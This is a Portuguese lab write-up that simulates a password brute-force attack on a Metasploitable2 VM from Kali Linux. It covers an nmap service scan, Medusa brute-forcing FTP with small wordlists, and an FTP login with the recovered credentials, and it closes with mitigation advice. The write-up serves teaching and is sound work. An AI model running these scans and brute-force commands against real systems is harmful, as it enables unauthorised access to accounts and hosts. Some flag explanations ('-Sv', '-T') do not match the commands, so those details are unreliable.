# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux


## Construindo o Ambiente

Nesse Laboratório, o objetivo é usar duas máquinas, com o intuito de simular um ataque pelo kali linux, com uma máquina vulnerável que é a metasploitable2.

Antes de tudo é necessário baixar as duas imagens das respectivas ISOs para começar o laboratório, o ambiente utilizado para criar as máquinas virtuais será o VirtualBox, depois de instalarmos as duas máquinas no VirtualBox, precisamos fazer algo necessário para tornar o ataque possível, deixar as duas máquinas na mesma rede, para que possam comunicar entre si. Para isso, deve-se ir em configurações no VirtualBox, em
Rede, logo na opção de Adaptador1, escolher a opção de placa de rede exclusiva para hospedeiro(host-only), isso para as duas máquinas, assim possibilitando a comunicação entre as duas máquinas. Para verificar se estão comunicando entre si deve ser realizado o seguinte comando:

`ping <ip_da_maquina_alvo>`

No nosso cenário como temos o ip da máquina vulnerável:

```
ping 192.168.1.3
```

Se como saída der que a maioria dos pacotes forem entregues significa que é possível a comunicação entre os dois. (Lembrando que nesse tipo de cenário, estamos imaginando que ambas as máquinas estão na mesma rede).

## Reconhecimento

Na vida real, um ataque não começa com a entrega de um payload no devido alvo, mas sim na etapa de reconhecimento do alvo. Como atacar um alvo em que você nem sabe o que têm de vulverável nele em questão?
Então temos a ferramenta certa utilizada nesse caso, o `NMAP`, que de forma resumida é uma ferramenta com o objetivo de escanear quais serviços estão disponíveis da máquina e quais não estão. Como já é uma ferramenta que já está instalada no kali linux, já podemos utiliza-lá, para entender o que o nmap faz, com seus respectivos argumentos para que seja feito de forma correta conforme os parâmetros definidos, podemos utilizar o comando nmap ```-help``` ou ```man help```.

Vamos escanear a máquina alvo para identificar quais serviços stão abertos, utilizando o seguinte comando no terminal:

`nmap -v -sV 192.168.1.3`

```nmap``` executar o comando.

``-v``  habilita verbosidade, aumentando as informações exibidas.

``-Sv`` realiza detecção de versão dos serviços rodando nas portas abertas do alvo.

```192.168.1.3``` ip da nossa máquina alvo.

Como saida obtemos:
```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-16 15:35 -0500
NSE: Loaded 48 scripts for scanning.
Initiating ARP Ping Scan at 15:35
Scanning 192.168.1.3 [1 port]
Completed ARP Ping Scan at 15:35, 0.04s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 15:35
Completed Parallel DNS resolution of 1 host. at 15:35, 0.50s elapsed
Initiating SYN Stealth Scan at 15:35
Scanning 192.168.1.3 [1000 ports]
Discovered open port 80/tcp on 192.168.1.3
Discovered open port 25/tcp on 192.168.1.3
Discovered open port 53/tcp on 192.168.1.3
Discovered open port 22/tcp on 192.168.1.3
Discovered open port 5900/tcp on 192.168.1.3
Discovered open port 3306/tcp on 192.168.1.3
Discovered open port 445/tcp on 192.168.1.3
Discovered open port 111/tcp on 192.168.1.3
Discovered open port 21/tcp on 192.168.1.3
Discovered open port 139/tcp on 192.168.1.3
Discovered open port 23/tcp on 192.168.1.3
Discovered open port 1099/tcp on 192.168.1.3
Discovered open port 512/tcp on 192.168.1.3
Discovered open port 514/tcp on 192.168.1.3
Discovered open port 2049/tcp on 192.168.1.3
Discovered open port 513/tcp on 192.168.1.3
Discovered open port 6667/tcp on 192.168.1.3
Discovered open port 5432/tcp on 192.168.1.3
Discovered open port 1524/tcp on 192.168.1.3
Discovered open port 8180/tcp on 192.168.1.3
Discovered open port 8009/tcp on 192.168.1.3
Discovered open port 6000/tcp on 192.168.1.3
Discovered open port 2121/tcp on 192.168.1.3
Completed SYN Stealth Scan at 15:35, 0.04s elapsed (1000 total ports)
Initiating Service scan at 15:35
Scanning 23 services on 192.168.1.3
Completed Service scan at 15:35, 11.06s elapsed (23 services on 1 host)
NSE: Script scanning 192.168.1.3.
Initiating NSE at 15:35
Completed NSE at 15:35, 0.08s elapsed
Initiating NSE at 15:35
Completed NSE at 15:35, 0.03s elapsed
Nmap scan report for 192.168.1.3
Host is up (0.000091s latency).
Not shown: 977 closed tcp ports (reset)
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp   open  telnet      Linux telnetd
25/tcp   open  smtp        Postfix smtpd
53/tcp   open  domain      ISC BIND 9.4.2
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp  open  rpcbind     2 (RPC #100000)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
512/tcp  open  exec        netkit-rsh rexecd
513/tcp  open  login       OpenBSD or Solaris rlogind
514/tcp  open  tcpwrapped
1099/tcp open  java-rmi    GNU Classpath grmiregistry
1524/tcp open  bindshell   Metasploitable root shell
2049/tcp open  nfs         2-4 (RPC #100003)
2121/tcp open  ftp         ProFTPD 1.3.1
3306/tcp open  mysql       MySQL 5.0.51a-3ubuntu5
5432/tcp open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
5900/tcp open  vnc         VNC (protocol 3.3)
6000/tcp open  X11         (access denied)
6667/tcp open  irc         UnrealIRCd
8009/tcp open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1
MAC Address: 08:00:27:C1:1A:F6 (Oracle VirtualBox virtual NIC)
Service Info: Hosts:  metasploitable.localdomain, irc.Metasploitable.LAN; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.02 seconds
Raw packets sent: 1001 (44.028KB) | Rcvd: 1001 (40.120KB)
``
```
O que podemos identifcar? que temos serviços que estão abertos, que serviram de possível exploração para o atacante em questão, como ftp, telnet, http ,mysql e etc. Certo, agora vamos imaginar da seguinte forma, o determinado atacante deseja acessar o serviço ftp, para realizar transferências de arquivos de sua máquina para a máquina alvo, podendo ser para vários objetivos, como implantar um backdoor ou enviar um payload. Mas para acessar tal serviço da máquina é preciso o nome do usuário e a senha do mesmo, imaginamos que o atacante está explorando um sistema real e vulnerável, em que não tenha a senha o que ele pode fazer? realizar brute force, ou seja, testar possibilidades de combinações para acessar tal serviço, algo que será feito no nosso lab.

## Brute Force

Mas antes de tudo, em cenários que o atacante precisa documentar, a possibilidade de usuários e senhas em um ataque, vamos criar dois arquivos um para possíveis usuários e outros para possíveis senhas, que são comuns. 

Da seguinte forma vamos executar os comandos:

```echo -e  "user\nmsfadmin\nadmin" > users.txt```  

```echo -e  "123456\npassword\nqwerty\nmsfadmin" > pass.txt```

```echo``` mostra a linha de texto.

```-e``` habilita a interpretação de sequências de escape com barra invertida.

```>``` salva a saída de um arquivo.

Depois de criarmos os arquivos, agora podemos de fato mexer com a ferramenta. Para executarmos a medusa, vamos seguir o seguinte comando:

```medusa -h 192.168.1.3 -U users.txt -P pass.txt -M ftp -t 6```

```medusa``` executando a ferramenta medusa.

```-h``` mira no determinado ip.

```-U``` ler os nomes de usuários do arquivo especificado.

```-P``` Ler as senhas especificadas no determinado arquivo.

```-T``` total números de hosts que serão testados.

A saída do comando fica:
```

Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks jmk@foofus.net

2026-12-16 16:03:14 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: user (1 of 3, 1 complete) Password: password (1 of 4 complete)
2026-12-16 16:03:14 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: user (1 of 3, 1 complete) Password: 123456 (2 of 4 complete)
2026-12-16 16:03:14 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: user (1 of 3, 1 complete) Password: msfadmin (3 of 4 complete)
2026-12-16 16:03:14 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: msfadmin (2 of 3, 2 complete) Password: password (1 of 4 complete)
2026-12-16 16:03:14 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: user (1 of 3, 2 complete) Password: qwerty (4 of 4 complete)
2026-12-16 16:03:14 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: msfadmin (2 of 3, 2 complete) Password: 123456 (2 of 4 complete)
2026-12-16 16:03:14 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: msfadmin (2 of 3, 2 complete) Password: msfadmin (3 of 4 complete)
2026-12-16 16:03:14 ACCOUNT FOUND: [ftp] Host: 192.168.1.3 User: msfadmin Password: msfadmin [SUCCESS]
2026-12-16 16:03:17 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: msfadmin (2 of 3, 4 complete) Password: qwerty (4 of 4 complete)
2026-12-16 16:03:17 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: admin (3 of 3, 4 complete) Password: password (1 of 4 complete)
2026-12-16 16:03:17 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: admin (3 of 3, 4 complete) Password: qwerty (2 of 4 complete)
2026-12-16 16:03:17 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: admin (3 of 3, 4 complete) Password: msfadmin (3 of 4 complete)
2026-12-16 16:03:17 ACCOUNT CHECK: [ftp] Host: 192.168.1.3 (1 of 1, 0 complete) User: admin (3 of 3, 4 complete) Password: 123456 (4 of 4 complete)

```
O comando em questão, retorna para a gente um sequência de combinações feitas com um determinado nome e uma senha, se olharmos na linha 8, veremos que a conta foi achada, dada sucesso para usuário msfadmin e senha msfadmin.

ftp 192.168.1.3
Connected to 192.168.1.3.
220 (vsFTPd 2.3.4)
Name (192.168.1.3:kali): 


Agora que sabemos o usuário e a senha vamos testar, para logar no serviço FTP da máquina alvo executamos:

```
ftp 192.168.1.3
```


Logo na saída aparece:


```
ftp 192.168.1.3
Connected to 192.168.1.3.
220 (vsFTPd 2.3.4)
Name (192.168.1.3:kali):
```

Colocamos o usuário e a senha que achamos:


```
ftp 192.168.1.3
Connected to 192.168.1.3.
220 (vsFTPd 2.3.4)
Name (192.168.1.3:kali): msfadmin
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> exit
421 Timeout.
```

Sucesso! Conseguimos logar na máquina alvo usando o serviço FTP, através da medusa.

## Conclusão

1 - Identificamos um serviço aberto, que tinha potencial de ser explorado, algo que acontece em muitos cenários da realidade em que são habilitados serviços, mesmo sem que estejam sendo utilizados, com isso uma maneira de mitigar seria desabilitar tais serviços sem uso.

2 - Senhas fracas, testando senhas bastante comuns pudemos observar que, além de a senha ser o próprio nome do usuário.

3 - Qualquer um pode fazer, basta apenas ter um computador e baixar a ferramenta, o que aumenta o cenário de ameaças.
